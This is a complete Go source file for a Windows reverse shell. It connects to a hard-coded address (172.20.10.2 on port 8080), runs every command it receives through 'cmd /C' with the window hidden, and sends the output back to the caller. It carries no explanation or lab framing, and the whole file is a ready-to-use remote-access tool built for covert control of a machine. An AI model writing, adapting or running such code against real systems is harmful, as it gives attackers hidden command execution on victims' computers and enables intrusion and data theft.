package main

import (
	"bufio"
	"net"
	"os"
	"os/exec"
	"syscall"
)

func main() {
	const IP string = "172.20.10.2"
	const PORT string = "8080"

	conn, err := net.Dial("tcp", IP+":"+PORT)
	if err != nil {
		os.Exit(0)
	}
	defer conn.Close()
	for {
		resp, err := bufio.NewReader(conn).ReadString('\n')
		if err != nil {
			os.Exit(0)
		}
		if string(resp) == "exit\n" {
			break

		} else {
			command := exec.Command("cmd", "/C", string(resp))
			command.SysProcAttr = &syscall.SysProcAttr{
				HideWindow: true,
			}
			cmd, err := command.CombinedOutput()
			_, err = conn.Write([]byte(cmd))
			if err != nil {
				os.Exit(0)
			}

		}

	}
}
